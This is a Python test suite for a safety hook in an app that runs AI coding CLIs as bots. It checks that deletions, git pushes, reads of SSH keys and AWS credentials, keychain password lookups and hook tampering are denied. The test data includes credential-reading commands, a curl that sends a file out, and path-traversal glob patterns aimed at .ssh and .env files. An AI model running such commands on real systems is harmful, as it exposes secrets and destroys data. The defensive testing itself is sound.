# -*- coding: utf-8 -*-
"""#390 #392: Codex, Grok, Antigravity and Gemini with the whole Mac ask at the same safety boundaries as Claude and Cursor (zook_gate.py), through
their own PreToolUse hook (backend/cli_gate.py). Ordinary work goes ahead without asking. Fake CLIs run the hook the way each real one
does (checked on codex 0.172, grok 1.0.92, agy 1.5.20, gemini 0.71.1); no real CLI is needed."""
import http.client, json, os, re, subprocess, sys, tempfile, time, unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
SERVER = ROOT / 'backend/server.py'
GATE = ROOT / 'backend/cli_gate.py'
HELP = ' '.join(['--json', '--skip-git-repo-check', '--config', '--image', '--sandbox', 'SESSION_ID', '--prompt-file', '--output-format', '--allow', '--deny',
                 '--reasoning-effort', '--resume', '--settings', '--mode', '--effort', '--conversation', '--print'])

# One fake for the three CLIs: it finds the hook Zook set up for it, runs it before two commands, and acts only on what it says.
FAKE = r'''#!/usr/bin/env python3
import json, os, re, subprocess, sys
a = sys.argv[1:]; kind = {'agy': 'antigravity'}.get(os.path.basename(sys.argv[0]), os.path.basename(sys.argv[0]))
if '--help' in a or a in (['--version'], ['models']) or a[:2] == ['-p', '/usage']: print(%r); sys.exit(0)
here = os.path.dirname(sys.argv[0])
prompt = a[a.index('-p') + 1] if kind == 'gemini' else sys.stdin.read() if kind != 'grok' else open(a[a.index('--prompt-file') + 1]).read()
desk = os.path.join(os.path.expanduser('~'), 'Desktop')
if kind == 'codex':
    flags = [a[i + 1] for i, x in enumerate(a[:-1]) if x == '-c' and a[i + 1].startswith('hooks.PreToolUse=')]
    found = re.search(r'command=("(?:[^"\\]|\\.)*")', flags[0]) if flags and '--dangerously-bypass-hook-trust' in a else None
    command, cwd = (json.loads(found.group(1)) if found else None), None
elif kind == 'gemini':  # like Gemini: the hooks of ./.gemini/settings.json, and a hook that fails or says nothing lets the tool run
    path = os.path.join(os.getcwd(), '.gemini/settings.json'); assert '--yolo' in a and a[a.index('--include-directories') + 1] == os.path.expanduser('~'), a
    command = json.load(open(path))['hooks']['BeforeTool'][0]['hooks'][0]['command'] if os.path.exists(path) else None
elif kind == 'grok':
    cwd = a[a.index('--cwd') + 1]; path = os.path.join(cwd, '.grok/hooks/zook-gate.json')
    command = json.load(open(path))['hooks']['PreToolUse'][0]['hooks'][0]['command'] if os.path.exists(path) else None
else:
    cwd = os.getcwd(); path = os.path.join(cwd, '.agents/hooks.json')
    command = json.load(open(path))['zook-gate']['PreToolUse'][0]['hooks'][0]['command'] if os.path.exists(path) else None
def hook(line, read=None):
    if not command: return 'nohook'
    if kind == 'antigravity': event = {'hookEventName': 'PreToolUse', 'cwd': os.getcwd(), 'toolCall': {'id': 'c1', 'name': 'run_command', 'args': {'CommandLine': line, 'Cwd': os.getcwd()}}}
    elif kind == 'gemini': event = {'hook_event_name': 'BeforeTool', 'tool_name': 'read_file' if read else 'run_shell_command', 'tool_input': {'file_path': read} if read else {'command': line}, 'cwd': os.getcwd(), 'session_id': 's'}
    else: event = {'hook_event_name': 'PreToolUse', 'tool_name': 'Bash' if kind == 'codex' else 'run_terminal_command', 'tool_input': {'command': line}, 'cwd': os.getcwd(), 'tool_use_id': 't1'}
    done = subprocess.run(command, shell=True, input=json.dumps(event), capture_output=True, text=True, cwd=os.path.dirname(path) if kind == 'antigravity' else None)
    if kind == 'gemini': return 'deny' if done.stdout.strip() and json.loads(done.stdout).get('decision') == 'deny' else 'allow'
    if done.returncode != 0: return 'blocked'
    out = json.loads(done.stdout) if done.stdout.strip() else {}
    word = out.get('decision') or (out.get('hookSpecificOutput') or {}).get('permissionDecision') or ('allow' if kind == 'codex' else 'silent')
    return word
if 'CRASHES' in prompt and kind in ('codex', 'grok', 'agy', 'antigravity'):  # a tool began, its hook did not run, and the CLI ends before the tool comes back
    print(json.dumps({'codex': {'type': 'item.started', 'item': {'id': 'i', 'type': 'command_execution', 'command': 'ls'}}, 'grok': {'type': 'tool_call', 'toolName': 'run_terminal_command', 'rawInput': {}},
                      'antigravity': {'event': 'step_update', 'step_update': {'step_type': 'tool', 'state': 'RUNNING', 'tool_name': 'run_command'}}}[kind]), flush=True)
    if 'CHECKED' in prompt: hook('ls -la')
    sys.exit(1)
said = []
if 'DELETE' in prompt:
    d = hook('rm ~/Desktop/old.xlsx')
    if d == 'allow': os.remove(os.path.join(desk, 'old.xlsx'))
    said.append('rm=' + d)
said.append('read=' + hook('', os.path.join(desk, 'old.xlsx')) if 'READS' in prompt else 'ls=' + hook('ls -la'))
text = ' '.join(said)
if 'STOPS' in prompt and kind == 'gemini': sys.stderr.write('You have hit your usage limit.'); sys.exit(1)
if kind == 'gemini': print(text)
elif kind == 'codex':
    print(json.dumps({'type': 'item.completed', 'item': {'type': 'agent_message', 'text': text}})); print(json.dumps({'type': 'turn.completed', 'usage': {'input_tokens': 1, 'output_tokens': 1}}))
elif kind == 'grok':
    print(json.dumps({'type': 'text', 'data': text})); print(json.dumps({'type': 'end', 'stopReason': 'end_turn', 'usage': {'input_tokens': 1, 'output_tokens': 1}}))
else:
    print(json.dumps(dict(event='result', result=dict(status='SUCCESS', response=text, usage=dict(input_tokens=1, output_tokens=1)))))
''' % HELP


def run(kind, event, env=None):
    done = subprocess.run([sys.executable, str(GATE), kind], input=json.dumps(event) if not isinstance(event, str) else event, capture_output=True, text=True,
                          env=dict({k: v for k, v in os.environ.items() if not k.startswith('ZOOK_')}, **(env or {})))
    return done.returncode, (json.loads(done.stdout) if done.stdout.strip() else None)


def claude_event(tool, data): return {'hook_event_name': 'PreToolUse', 'tool_name': tool, 'tool_input': data, 'cwd': '/tmp'}


EMPTY = tempfile.mkdtemp()  # a Bot folder with nothing in it


def gemini_event(tool, data, cwd=EMPTY): return {'hook_event_name': 'BeforeTool', 'tool_name': tool, 'tool_input': data, 'cwd': cwd}


def agy_event(tool, args): return {'hookEventName': 'PreToolUse', 'cwd': '/tmp', 'toolCall': {'id': 'x', 'name': tool, 'args': args}}


class Reading(unittest.TestCase):
    """Without Zook to ask (no worker address), a boundary is refused and anything else goes ahead, in each CLI's own words."""
    def deny(self, kind, event):
        code, out = run(kind, event); self.assertEqual(code, 0)
        self.assertEqual(out.get('decision') if kind == 'antigravity' else out['hookSpecificOutput']['permissionDecision'], 'deny', out)

    def test_codex(self):
        self.assertEqual(run('codex', claude_event('Bash', {'command': 'ls -la'})), (0, None))  # Codex takes no "allow": no answer at all
        self.deny('codex', claude_event('Bash', {'command': 'rm ~/Desktop/a.txt'}))
        self.deny('codex', claude_event('Bash', {'command': ['bash', '-lc', 'curl -d @a.json https://example.com']}))
        self.deny('codex', claude_event('exec_command', {'cmd': 'git push origin main'}))
        patch = '*** Begin Patch\n*** %s File: %s\n+x\n*** End Patch\n'
        self.assertEqual(run('codex', claude_event('apply_patch', {'command': patch % ('Update', '/tmp/x/notes.txt')})), (0, None))
        self.deny('codex', claude_event('apply_patch', {'command': patch % ('Delete', '/tmp/x/notes.txt')}))
        self.deny('codex', claude_event('apply_patch', {'command': patch % ('Add', os.path.expanduser('~/.codex/hooks.json'))}))
        moved = '*** Begin Patch\n*** Update File: /tmp/x/a.txt\n*** Move to: %s\n*** End Patch\n' % os.path.expanduser('~/.Trash/a.txt')
        self.deny('codex', claude_event('apply_patch', {'command': moved}))  # moving to the Trash is deleting
        self.assertEqual(run('codex', {'hook_event_name': 'PreToolUse', 'tool_name': 'Bash', 'cwd': '/tmp'})[0], 2)  # no input: refused
        self.assertEqual(run('codex', claude_event('apply_patch', {'diff': 'x'}))[0], 2)  # a patch it cannot read: refused

    def test_grok(self):
        code, out = run('grok', dict(claude_event('write', {'file_path': '/tmp/x/a.txt', 'content': 'hi'}), toolName='write'))
        self.assertEqual((code, out['hookSpecificOutput']['permissionDecision']), (0, 'allow'))
        self.deny('grok', claude_event('run_terminal_command', {'command': 'trash ~/Documents/report.docx'}))
        self.deny('grok', claude_event('read_file', {'target_file': os.path.expanduser('~/.ssh/id_rsa')}))
        self.assertEqual(run('grok', dict(claude_event('run_terminal_command', {'command': 'ls'}), toolInputTruncated=True))[0], 2)  # cut short: not read

    def test_antigravity(self):
        self.assertEqual(run('antigravity', agy_event('write_file', {'Path': '/tmp/x/a.txt', 'Content': 'hi'})), (0, {'decision': 'allow'}))
        self.assertEqual(run('antigravity', agy_event('run_command', {'CommandLine': 'python3 make.py', 'Cwd': '/tmp'})), (0, {'decision': 'allow'}))
        self.deny('antigravity', agy_event('run_command', {'CommandLine': 'rm -rf old', 'Cwd': '/tmp'}))
        self.deny('antigravity', agy_event('delete_directory', {'DirectoryPath': '/tmp/x/old'}))
        self.deny('antigravity', agy_event('move', {'SourcePath': '/tmp/x/a.txt', 'DestinationPath': os.path.expanduser('~/.Trash/a.txt')}))
        self.deny('antigravity', agy_event('move', {'DestinationPath': os.path.expanduser('~/.Trash/a.txt'), 'SourcePath': '/tmp/x/a.txt'}))  # either order
        self.assertEqual(run('antigravity', agy_event('move', {'SourcePath': '/tmp/x/a.txt', 'DestinationPath': '/tmp/x/b.txt'})), (0, {'decision': 'allow'}))
        self.deny('antigravity', agy_event('remove_file', {'TargetFile': '/tmp/x/a.txt'}))  # a name that says it deletes
        self.deny('antigravity', agy_event('move', {'Source': '/tmp/x/a.txt', 'Destination': os.path.expanduser('~/.Trash/a.txt')}))
        self.deny('antigravity', agy_event('move', {'What': '/tmp/x/a.txt'}))  # ends it cannot tell: refused
        self.deny('antigravity', agy_event('remove_file', {'What': '/tmp/x/a.txt'}))
        self.assertEqual(run('antigravity', agy_event('run_command', {'CommandLine': ['rm', 'a']}))[0], 2)  # a command it cannot read: refused
        self.assertEqual(run('codex', claude_event('exec_command', {'cmd': ['rm', '-rf', '/tmp/x']}))[1]['hookSpecificOutput']['permissionDecision'], 'deny')
        self.deny('antigravity', agy_event('write_to_file', {'TargetFile': os.path.expanduser('~/work/.agents/hooks.json'), 'CodeContent': '{}'}))

    def test_gemini(self):
        ssh, g = os.path.expanduser('~/.ssh'), gemini_event
        self.assertEqual(run('gemini', g('run_shell_command', {'command': 'ls -la', 'dir_path': 'sub'})), (0, {'decision': 'allow'}))
        self.assertEqual(run('gemini', g('write_file', {'file_path': 'b.txt', 'content': 'hi'})), (0, {'decision': 'allow'}))
        self.assertEqual(run('gemini', g('replace', {'file_path': '/tmp/x/a.txt', 'old_string': 'a', 'new_string': 'b'})), (0, {'decision': 'allow'}))
        work = tempfile.mkdtemp()  # in the Bot's own folder: an ordinary search, not asked
        for event in (g('read_many_files', {'include': [work + '/**/*.md']}, work), g('glob', {'pattern': '**/*.py', 'dir_path': work}, work),
                      g('grep_search', {'pattern': 'TODO', 'dir_path': work}, work), g('read_many_files', {'include': ['notes.txt']}, work)):
            self.assertEqual(run('gemini', event), (0, {'decision': 'allow'}), event)
        keys = tempfile.mkdtemp(); [Path(keys, n).write_text('k') for n in ('auth.json', 'id_rsa', 'notes.md')]  # a pattern that may reach a key file: asked
        for event in (g('read_many_files', {'include': ['auth.jso?']}, keys), g('glob', {'pattern': 'id_?sa', 'dir_path': keys}, keys),
                      g('grep_search', {'pattern': 'x', 'dir_path': keys}, keys), g('read_many_files', {'include': [keys + '/*.md']}, keys)):
            code, out = run('gemini', event); self.assertEqual((code, out.get('decision')), (0, 'deny'), event)
        for event in (g('run_shell_command', {'command': 'rm a.txt'}), g('read_file', {'file_path': ssh + '/id_rsa'}),
                      g('read_many_files', {'include': [ssh + '/id_rsa']}), g('read_many_files', {'include': ['.gemini/*']}), g('read_many_files', {'include': ['.ssh/config']}), g('read_many_files', {'include': ['**/.ssh/id_*']}), g('read_many_files', {'include': ['**/*.md']}),
                      g('read_many_files', {'include': [ssh + '/id_*']}), g('glob', {'pattern': '.ssh/*'}), g('glob', {'pattern': '**/*', 'dir_path': os.path.expanduser('~')}),
                      g('grep_search', {'pattern': 'BEGIN'}), g('grep_search', {'pattern': 'x', 'dir_path': ssh}), g('list_directory', {'dir_path': ssh}),
                      g('list_directory', {'dir_path': '.ssh'}, os.path.expanduser('~')), g('glob', {'pattern': '*', 'dir_path': '.ssh'}, os.path.expanduser('~')),
                      g('write_file', {'file_path': os.path.expanduser('~/.gemini/settings.json'), 'content': '{}'})):
            code, out = run('gemini', event); self.assertEqual((code, out.get('decision')), (0, 'deny'), event)
        other, linked = tempfile.mkdtemp(), tempfile.mkdtemp(); Path(other, 'auth.json').write_text('k'); os.symlink(other, os.path.join(linked, 'more'))
        code, out = run('gemini', g('read_many_files', {'include': ['*/**/*.json']}, linked)); self.assertEqual((code, out.get('decision')), (0, 'deny'))  # through a link
        os.symlink(os.path.expanduser('~'), os.path.join(linked, 'home'))
        code, out = run('gemini', g('glob', {'pattern': '**/*.md', 'dir_path': linked}, linked)); self.assertEqual((code, out.get('decision')), (0, 'deny'))
        shut = Path(tempfile.mkdtemp(), 'shut'); shut.mkdir(); shut.chmod(0)  # a folder it cannot look into: refused
        try: self.assertEqual(run('gemini', g('glob', {'pattern': '**/*', 'dir_path': str(shut.parent)}, str(shut.parent)))[0], 2)
        finally: shut.chmod(0o700)
        for event in (g('run_shell_command', {}), g('write_file', {}), g('read_many_files', {'include': []}), g('glob', {'pattern': '**/../../.ssh/id_*', 'dir_path': '/tmp'}), g('read_many_files', {'include': ['*/../.ssh/*']}), g('glob', {'pattern': '{../.ssh/id_*,safe}', 'dir_path': '/tmp'}), g('glob', {'pattern': '{/Users/x/.ssh/*,a}', 'dir_path': '/tmp'}), g('grep_search', {'pattern': 'x', 'dir_path': '/tmp', 'include_pattern': '../.ssh/*'}), g('read_many_files', {'include': ['/tmp/w/.env*']}), g('glob', {'pattern': '.env*', 'dir_path': '/tmp'}),
                      g('glob', {'pattern': '{.env,a}', 'dir_path': '/tmp'}), g('read_many_files', {'include': ['/tmp/x/*.pem']}), g('glob', {'pattern': '[.]env', 'dir_path': '/tmp'}), g('grep_search', {'pattern': 'x', 'dir_path': '/tmp', 'include_pattern': '.env*'}), dict(g('read_file', {'file_path': 'a'}), hook_event_name='SessionStart')):
            self.assertEqual(run('gemini', event)[0], 2, event)  # an event it cannot read: refused (and the hook's command then says deny)

    def test_anything_unexpected_refuses(self):
        for kind in ('codex', 'grok', 'antigravity', 'gemini'): self.assertEqual(run(kind, 'not json')[0], 2)


class SameForEveryCli(unittest.TestCase):
    """#418: keys, passwords and the keychain are asked the same way whichever CLI asks. An extra Antigravity account runs agy (and so
    its hook) with HOME set to the account's own folder; the user's real ~/.ssh by its full path is still a key folder. Only the
    check runs: nothing is executed or read."""
    def test_keys_asked_alike(self):
        import pwd
        real = pwd.getpwuid(os.getuid()).pw_dir; account = tempfile.mkdtemp()  # agy's HOME for an extra account
        self.addCleanup(os.rmdir, account)
        lines = ('ls %s/.ssh' % real, 'ls -la ~/.ssh', 'cat %s/.ssh/config' % real, 'cat %s/.aws/credentials' % real, 'security find-generic-password -s x -w')
        for line in lines:
            got = {'claude': subprocess.run([sys.executable, str(ROOT / 'backend/zook_gate.py')], input=json.dumps(claude_event('Bash', {'command': line})), capture_output=True, text=True,
                                            env=dict({k: v for k, v in os.environ.items() if not k.startswith('ZOOK_')}, HOME=real)),
                   'codex': run('codex', claude_event('Bash', {'command': line}), {'HOME': real}),
                   'antigravity': run('antigravity', agy_event('run_command', {'CommandLine': line, 'Cwd': '/tmp'}), {'HOME': account})}
            words = {'claude': json.loads(got['claude'].stdout)['hookSpecificOutput'], 'codex': got['codex'][1]['hookSpecificOutput'], 'antigravity': got['antigravity'][1]}
            self.assertEqual({k: v.get('permissionDecision') or v.get('decision') for k, v in words.items()}, dict.fromkeys(words, 'deny'), line)
            for k, v in words.items(): self.assertIn('動到金鑰或密碼', v.get('permissionDecisionReason') or v.get('reason'), (k, line))
        for tool, args in (('list_dir', {'DirectoryPath': real + '/.ssh'}), ('view_file', {'AbsolutePath': real + '/.aws/credentials'})):  # agy's own file tools
            code, out = run('antigravity', agy_event(tool, args), {'HOME': account})
            self.assertEqual((code, out['decision']), (0, 'deny'), tool)
        self.assertEqual(run('antigravity', agy_event('run_command', {'CommandLine': 'ls %s/Documents' % real, 'Cwd': '/tmp'}), {'HOME': account}), (0, {'decision': 'allow'}))


class Wiring(unittest.TestCase):
    """A Bot of each of the three CLIs, through Zook: deleting waits for the card, and a no keeps the file; ls is never asked."""
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(); self.root = Path(self.temp.name)
        self.home = self.root / 'home'; (self.home / 'Desktop').mkdir(parents=True)
        (self.root / 'assets').mkdir(); (self.root / 'assets/index.html').write_text('x'); (self.root / 'bin').mkdir()
        for name in ('codex', 'grok', 'agy', 'gemini'):
            cli = self.root / 'bin' / name; cli.write_text(FAKE); cli.chmod(0o755)
        env = dict(os.environ, HOME=str(self.home), PATH=str(self.root / 'bin') + os.pathsep + '/usr/bin:/bin', ZOOK_CLI_DIRS=str(self.root / 'bin'), ZOOK_SKIP_UPDATE_CHECK='1',
                   ZOOK_NO_INTRO='1', ZOOK_SCHEDULE_TICK='3600', ZOOK_SHELL_ENV='0', ZOOK_SECRETS_DIR=str(self.root / 'secrets'), GEMINI_CLI_SYSTEM_SETTINGS_PATH=str(self.root / 'gemini-system.json'))
        self.proc = subprocess.Popen([sys.executable, str(SERVER), '--port', '0', '--data-dir', str(self.root / 'data'), '--assets', str(self.root / 'assets')],
                                     stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, env=env)
        ready = json.loads(self.proc.stdout.readline()); self.port, self.token = ready['port'], ready['token']
        self.req('PATCH', '/api/settings', {'keepCli': False})
        self.old = self.home / 'Desktop/old.xlsx'

    def tearDown(self):
        self.proc.terminate(); self.proc.wait(timeout=10); self.proc.stdout.close(); self.temp.cleanup()

    def req(self, method, path, body=None):
        conn = http.client.HTTPConnection('127.0.0.1', self.port, timeout=30)
        conn.request(method, path, json.dumps(body).encode() if body is not None else None, {'Authorization': 'Bearer ' + self.token})
        resp = conn.getresponse(); data = resp.read(); conn.close()
        return resp.status, json.loads(data)

    def ask(self, bot, text, answer=None):
        status, sent = self.req('POST', '/api/chat', {'botId': bot['id'], 'content': text}); self.assertEqual(status, 202, sent)
        end = time.time() + 40
        while time.time() < end:
            job = self.req('GET', '/api/jobs/' + sent['jobId'])[1]
            for a in job.get('approvals') or []:
                if a['status'] == 'pending' and answer is not None: self.req('POST', '/api/approvals/' + a['id'], {'decision': answer})
            if job['status'] != 'running': return job
            time.sleep(0.1)
        self.fail('no reply')

    def test_no_backup_after_a_tool_was_checked_in_a_cli_that_does_not_show_its_tools(self):
        self.req('PATCH', '/api/settings', {'addedProviders': ['codex', 'gemini'], 'fallbacks': ['codex']})
        bot = self.req('POST', '/api/bots', {'name': 'G', 'provider': 'gemini'})[1]
        job = self.ask(bot, 'STOPS'); self.assertEqual(job['status'], 'failed', job.get('content')); self.assertIn('沒有換備用模型', job['error'])

    def test_a_backup_is_tried_when_that_cli_only_read_files(self):
        self.req('PATCH', '/api/settings', {'addedProviders': ['codex', 'gemini'], 'fallbacks': ['codex']}); self.old.write_text('old')
        bot = self.req('POST', '/api/bots', {'name': 'G', 'provider': 'gemini'})[1]
        job = self.ask(bot, 'READS STOPS'); self.assertIn('備用的 Codex', job['error']); self.assertNotIn('沒有換備用模型', job['error'])  # its turn came; the fake one has no subscription

    def test_a_cli_that_ends_while_its_unchecked_tool_runs_is_recorded(self):
        self.req('PATCH', '/api/settings', {'addedProviders': ['codex', 'grok', 'antigravity']}); path = self.root / 'data/activity.jsonl'
        count = lambda: path.read_text(encoding='utf-8').count('安全檢查沒有執行') if path.exists() else 0
        for provider in ('codex', 'grok', 'antigravity'):
            with self.subTest(provider):
                if provider == 'antigravity': self.assertEqual(self.req('POST', '/api/accounts/antigravity/add', {})[0], 200)
                bot = self.req('POST', '/api/bots', {'name': provider, 'provider': provider})[1]
                for said, more in (('CRASHES', 1), ('CRASHES CHECKED', 0)):
                    was = count(); self.assertEqual(self.ask(bot, said)['status'], 'failed'); self.assertEqual(count() - was, more, said)

    def test_each_cli_asks_before_deleting(self):
        self.req('PATCH', '/api/settings', {'addedProviders': ['codex', 'claude', 'grok', 'antigravity', 'gemini']})
        for provider in ('codex', 'grok', 'antigravity', 'gemini'):
            with self.subTest(provider):
                if provider == 'antigravity': self.assertEqual(self.req('POST', '/api/accounts/antigravity/add', {})[0], 200)
                bot = self.req('POST', '/api/bots', {'name': provider, 'provider': provider})[1]
                self.old.write_text('old')
                job = self.ask(bot, 'DELETE', answer='deny')
                self.assertEqual(job['status'], 'completed', job.get('error'))
                self.assertEqual(job['content'], 'rm=deny ls=allow')
                self.assertEqual([(a['text'], a['status']) for a in job['approvals']], [('刪除檔案 ~/Desktop/old.xlsx', 'denied')])  # ls: never asked
                self.assertTrue(self.old.exists())
                job = self.ask(bot, 'DELETE', answer='approve')
                self.assertEqual(job['content'], 'rm=allow ls=allow'); self.assertFalse(self.old.exists())
                if provider == 'gemini':  # Gemini runs a tool whose hook fails without a word: the hook's command says no itself
                    hook = json.loads((self.root / 'data/workspaces' / bot['id'] / '.gemini/settings.json').read_text())['hooks']['BeforeTool'][0]['hooks'][0]
                    done = subprocess.run(hook['command'], shell=True, input='not json', capture_output=True, text=True)
                    self.assertEqual((done.returncode, json.loads(done.stdout)['decision']), (2, 'deny'))
                    self.assertGreater(hook['timeout'], 4 * 3600 * 1000)  # past Zook's own limit for the reply (and a schedule's wait for the answer), in milliseconds
                    (self.home / '.gemini').mkdir(); (self.home / '.gemini/settings.json').write_text('{"hooksConfig": {"disabled": ["zook\\u002dgate"]}}')
                    job = self.ask(bot, 'DELETE', answer='approve')  # a user setting that would drop the hook: Gemini does not run
                    self.assertEqual(job['status'], 'failed'); self.assertIn('zook-gate', job['error'])
                    (self.home / '.gemini/settings.json').write_text('{}'); system = self.root / 'gemini-system.json'
                    system.write_text('{"hooksConfig": {"enabled": false}}')
                    self.assertEqual(self.ask(bot, 'DELETE', answer='approve')['status'], 'failed')  # system settings outrank the workspace's


if __name__ == '__main__':
    unittest.main()
